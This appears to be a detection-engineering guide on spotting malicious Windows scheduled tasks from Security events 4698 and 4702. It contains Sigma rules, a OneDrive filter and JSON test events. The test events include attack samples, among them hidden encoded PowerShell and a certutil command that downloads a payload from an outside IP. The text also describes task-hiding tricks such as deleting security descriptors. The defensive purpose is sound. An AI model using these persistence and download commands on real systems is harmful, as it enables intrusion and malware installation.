---
icon: clock
title: Scheduled tasks
description: Catch scheduled tasks that run from user folders or script hosts, from event 4698 instead of the schtasks command line.
badges: ["4698", "4702", "T1053.005", "filters"]
attack: ["T1053.005"]
---

> [!TIP] Do this
> 1. Turn on "Audit Other Object Access Events" and alert on Security event 4698 when the task XML points at a user-writable folder or a script host.
> 2. Match the unexpanded forms too (`%LocalAppData%`, `%Temp%`, `%ComSpec%`), because PowerShell and the COM API store them as typed.
> 3. Copy the rule for event 4702 so a hijacked Microsoft task is caught as well, and exclude per-user updaters in a [filter file](/docs/pipelines/filters).

## Tasks without schtasks

Most scheduled task rules start from `schtasks.exe /create`, which is fine for commodity loaders and useless against an operator who has read the same rules. `Register-ScheduledTask` in PowerShell, the `Schedule.Service` COM object in a VBScript, and every C2 framework's built-in task module all talk to the Task Scheduler service directly, so no `schtasks.exe` process is ever created. The quieter operators go one step further and edit the action of a task that already exists, such as a Microsoft maintenance task, so there is no new task name to spot in a listing either.

The Security log sees all of these, because the Task Scheduler service writes the events itself whichever API made the change. Event 4698 records a new task and 4702 an updated one, and both carry the full task XML, in `TaskContent` and `TaskContentNew` respectively. They need the advanced audit setting "Audit Other Object Access Events", which SigmaHQ's [Suspicious Scheduled Task Creation](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/builtin/security/win_security_susp_scheduled_task_creation.yml) rule calls out in its `definition`.

| Source | Event | Tells you |
| --- | --- | --- |
| Security | 4698 | A new task, with the creating account in `SubjectUserName` and the whole XML in `TaskContent` |
| Security | 4702 | A changed task, with the new XML in `TaskContentNew` |
| TaskScheduler operational | 106, 140, 141 | Registered, updated and deleted, by name only |
| TaskScheduler operational | 129 | The task started a process, with its `Path` |

The TaskScheduler operational log is off by default, as SigmaHQ's [execution from suspicious locations](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/builtin/taskscheduler/win_taskscheduler_execution_from_susp_locations.yml) rule notes. I'd still turn it on, because event 129 tells you the task ran, which 4698 cannot.

## The broken rule

This is a trimmed version of SigmaHQ's 4698 rule. SigmaHQ requires a suspicious folder and a script host together, which misses a plain EXE dropped in `AppData`, so this version alerts on either and leaves the noise to filters.

```sigma live targets="splunk,esql@ecs_windows" focus="6-21"
title: Scheduled task runs from a user folder or script host
logsource:
  product: windows
  service: security
detection:
  selection_eid:
    EventID: 4698
  selection_paths:
    TaskContent|contains:
      - '\AppData\'
      - '\Users\Public\'
      - '\Windows\Temp\'
      - '\ProgramData\'
  selection_hosts:
    TaskContent|contains:
      - 'powershell'
      - 'pwsh'
      - 'mshta'
      - 'rundll32'
      - 'regsvr32'
      - 'wscript'
      - 'cscript'
      - 'cmd.exe</Command>'
  condition: selection_eid and (selection_paths or selection_hosts)
level: medium
```
```json events
[
  {"_expect": true, "_note": "schtasks creates a logon task that runs a payload from the Public folder", "EventID": 4698, "SubjectUserName": "alice", "TaskName": "\\ContosoSync", "TaskContent": "<Task><Triggers><LogonTrigger/></Triggers><Actions><Exec><Command>C:\\Users\\Public\\svc.exe</Command></Exec></Actions></Task>"},
  {"_expect": true, "_note": "A loader registers a task that runs hidden, encoded PowerShell", "EventID": 4698, "SubjectUserName": "alice", "TaskName": "\\Microsoft\\Windows\\Maintenance\\Cleanup", "TaskContent": "<Task><Triggers><TimeTrigger/></Triggers><Actions><Exec><Command>powershell.exe</Command><Arguments>-w hidden -nop -enc SQBFAFgA</Arguments></Exec></Actions></Task>"},
  {"_expect": true, "_note": "Register-ScheduledTask stores the AppData path as an unexpanded variable", "EventID": 4698, "SubjectUserName": "alice", "TaskName": "\\EdgeUpdateCore", "TaskContent": "<Task><Triggers><LogonTrigger/></Triggers><Actions><Exec><Command>%LocalAppData%\\Microsoft\\EdgeCore\\msedgeupd.exe</Command></Exec></Actions></Task>"},
  {"_expect": true, "_note": "A COM-created task starts cmd through the ComSpec variable", "EventID": 4698, "SubjectUserName": "alice", "TaskName": "\\Updater", "TaskContent": "<Task><Triggers><BootTrigger/></Triggers><Actions><Exec><Command>%ComSpec%</Command><Arguments>/c certutil -urlcache -f http://203.0.113.7/p.txt %Temp%\\p.exe</Arguments></Exec></Actions></Task>"},
  {"_expect": false, "_note": "Google Update registers its machine-wide updater from Program Files", "EventID": 4698, "SubjectUserName": "SYSTEM", "TaskName": "\\GoogleUpdateTaskMachineUA", "TaskContent": "<Task><Triggers><TimeTrigger/></Triggers><Actions><Exec><Command>C:\\Program Files (x86)\\Google\\Update\\GoogleUpdate.exe</Command><Arguments>/ua /installsource scheduler</Arguments></Exec></Actions></Task>"}
]
```

Two of the four attacks get through. Before reading on, look at the `<Command>` values in those two events and work out which strings the rule needs.

## The fix

`schtasks /tr` runs inside `cmd.exe`, which expands `%LocalAppData%` before the task is saved, so most rules only ever see the expanded path. PowerShell's `New-ScheduledTaskAction` and the COM API store the string as the operator typed it, and Task Scheduler expands it at run time, so the XML holds `%LocalAppData%` and `%ComSpec%` instead of the folder and binary names. The fix adds those forms, the same way SigmaHQ's [schtasks environment folder](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_schtasks_env_folder.yml) rule lists `%AppData%` and `%Public%`.

Per-user updaters are the main source of noise. OneDrive registers one task per user that runs from `%LocalAppData%`, which the fixed rule now matches, so the filter below lets it through by task name and full command together. The last event is an operator who borrowed the OneDrive task name for their own payload.

```sigma live targets="splunk,esql@ecs_windows" focus="14-19,30"
title: Scheduled task runs from a user folder or script host
id: 5b2e7c41-8d3a-4f19-a6e2-1c9d4b7f0e83
logsource:
  product: windows
  service: security
detection:
  selection_eid:
    EventID: 4698
  selection_paths:
    TaskContent|contains:
      - '\AppData\'
      - '\Users\Public\'
      - '\Windows\Temp\'
      - '\ProgramData\'
      - '%AppData%'
      - '%LocalAppData%'
      - '%Temp%'
      - '%Public%'
      - '%ProgramData%'
  selection_hosts:
    TaskContent|contains:
      - 'powershell'
      - 'pwsh'
      - 'mshta'
      - 'rundll32'
      - 'regsvr32'
      - 'wscript'
      - 'cscript'
      - 'cmd.exe</Command>'
      - '%ComSpec%'
  condition: selection_eid and (selection_paths or selection_hosts)
level: medium
```
```json events
[
  {"_expect": true, "_note": "schtasks creates a logon task that runs a payload from the Public folder", "EventID": 4698, "SubjectUserName": "alice", "TaskName": "\\ContosoSync", "TaskContent": "<Task><Triggers><LogonTrigger/></Triggers><Actions><Exec><Command>C:\\Users\\Public\\svc.exe</Command></Exec></Actions></Task>"},
  {"_expect": true, "_note": "A loader registers a task that runs hidden, encoded PowerShell", "EventID": 4698, "SubjectUserName": "alice", "TaskName": "\\Microsoft\\Windows\\Maintenance\\Cleanup", "TaskContent": "<Task><Triggers><TimeTrigger/></Triggers><Actions><Exec><Command>powershell.exe</Command><Arguments>-w hidden -nop -enc SQBFAFgA</Arguments></Exec></Actions></Task>"},
  {"_expect": true, "_note": "Register-ScheduledTask stores the AppData path as an unexpanded variable", "EventID": 4698, "SubjectUserName": "alice", "TaskName": "\\EdgeUpdateCore", "TaskContent": "<Task><Triggers><LogonTrigger/></Triggers><Actions><Exec><Command>%LocalAppData%\\Microsoft\\EdgeCore\\msedgeupd.exe</Command></Exec></Actions></Task>"},
  {"_expect": true, "_note": "A COM-created task starts cmd through the ComSpec variable", "EventID": 4698, "SubjectUserName": "alice", "TaskName": "\\Updater", "TaskContent": "<Task><Triggers><BootTrigger/></Triggers><Actions><Exec><Command>%ComSpec%</Command><Arguments>/c certutil -urlcache -f http://203.0.113.7/p.txt %Temp%\\p.exe</Arguments></Exec></Actions></Task>"},
  {"_expect": false, "_note": "Google Update registers its machine-wide updater from Program Files", "EventID": 4698, "SubjectUserName": "SYSTEM", "TaskName": "\\GoogleUpdateTaskMachineUA", "TaskContent": "<Task><Triggers><TimeTrigger/></Triggers><Actions><Exec><Command>C:\\Program Files (x86)\\Google\\Update\\GoogleUpdate.exe</Command><Arguments>/ua /installsource scheduler</Arguments></Exec></Actions></Task>"},
  {"_expect": false, "_note": "OneDrive registers its per-user updater task", "EventID": 4698, "SubjectUserName": "alice", "TaskName": "\\OneDrive Standalone Update Task-S-1-5-21-1004336348-1177238915-682003330-1104", "TaskContent": "<Task><Triggers><TimeTrigger/></Triggers><Actions><Exec><Command>%localappdata%\\Microsoft\\OneDrive\\OneDriveStandaloneUpdater.exe</Command><Arguments>/reporting</Arguments></Exec></Actions></Task>"},
  {"_expect": true, "_note": "An operator names their task after the OneDrive updater", "EventID": 4698, "SubjectUserName": "alice", "TaskName": "\\OneDrive Standalone Update Task-S-1-5-21-1004336348-1177238915-682003330-1104", "TaskContent": "<Task><Triggers><LogonTrigger/></Triggers><Actions><Exec><Command>%localappdata%\\Temp\\odu.exe</Command></Exec></Actions></Task>"}
]
```
```yaml filter focus="8-10"
title: OneDrive per-user updater task
logsource:
  product: windows
  service: security
filter:
  rules:
    - 5b2e7c41-8d3a-4f19-a6e2-1c9d4b7f0e83 # Scheduled task runs from a user folder or script host
  selection:
    TaskName|startswith: '\OneDrive Standalone Update Task-S-1-5-21-'
    TaskContent|contains: '<Command>%localappdata%\Microsoft\OneDrive\OneDriveStandaloneUpdater.exe</Command>'
  condition: not selection
```

All seven events behave as expected. The filter needs the task name and the exact command to agree, which is why the borrowed name still alerts. It still trusts a path the user can write to, so a payload saved as `OneDriveStandaloneUpdater.exe` in that folder would pass, which is the same trade-off as the Spotify filter on [Run keys](/docs/deeper/run-keys).

## Hijacked and hidden tasks

An operator who knows about 4698 will edit an existing task instead, and that writes 4702 with the new XML in `TaskContentNew`. I deploy a second copy of the fixed rule with `EventID: 4702` and the field renamed, which is what SigmaHQ's [Suspicious Scheduled Task Update](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/builtin/security/win_security_susp_scheduled_task_update.yml) does, and I give it high severity, because administrators rarely repoint a Microsoft task at `AppData`.

Tarrask, the HAFNIUM tool Microsoft described in 2022, hid its tasks from `schtasks /query` and the Task Scheduler console by deleting the task's security descriptor from the registry, and a related trick zeroes the task's `Index` value under `TaskCache\Tree`. Both need SYSTEM and both happen after creation, so the 4698 event is already in your SIEM by then. SigmaHQ's [index tamper rule](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/registry/registry_set/registry_set_hide_scheduled_task_via_index_tamper.yml) catches the second with Sysmon registry events.

I run the 4698 rule at medium and send it to triage rather than paging anyone, because enterprise software registers tasks all day. The two that page are the 4702 copy and the index tamper rule. If 4698 stops arriving from a host altogether, that is an audit policy change, which [Log tampering](/docs/deeper/log-tampering) covers with event 4719.

## References

- [SigmaHQ: Suspicious Scheduled Task Creation](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/builtin/security/win_security_susp_scheduled_task_creation.yml)
- [SigmaHQ: Suspicious Scheduled Task Update](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/builtin/security/win_security_susp_scheduled_task_update.yml)
- [SigmaHQ: Schedule Task Creation From Env Variable Or Potentially Suspicious Path Via Schtasks.EXE](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_schtasks_env_folder.yml)
- [SigmaHQ: Scheduled Task Executed From A Suspicious Location](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/builtin/taskscheduler/win_taskscheduler_execution_from_susp_locations.yml)
- [SigmaHQ: Hide Schedule Task Via Index Value Tamper](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/registry/registry_set/registry_set_hide_scheduled_task_via_index_tamper.yml)
- [Microsoft: Tarrask malware uses scheduled tasks for defense evasion](https://www.microsoft.com/en-us/security/blog/2022/04/12/tarrask-malware-uses-scheduled-tasks-for-defense-evasion/)
- [ATT&CK T1053.005: Scheduled Task](https://attack.mitre.org/techniques/T1053/005/)
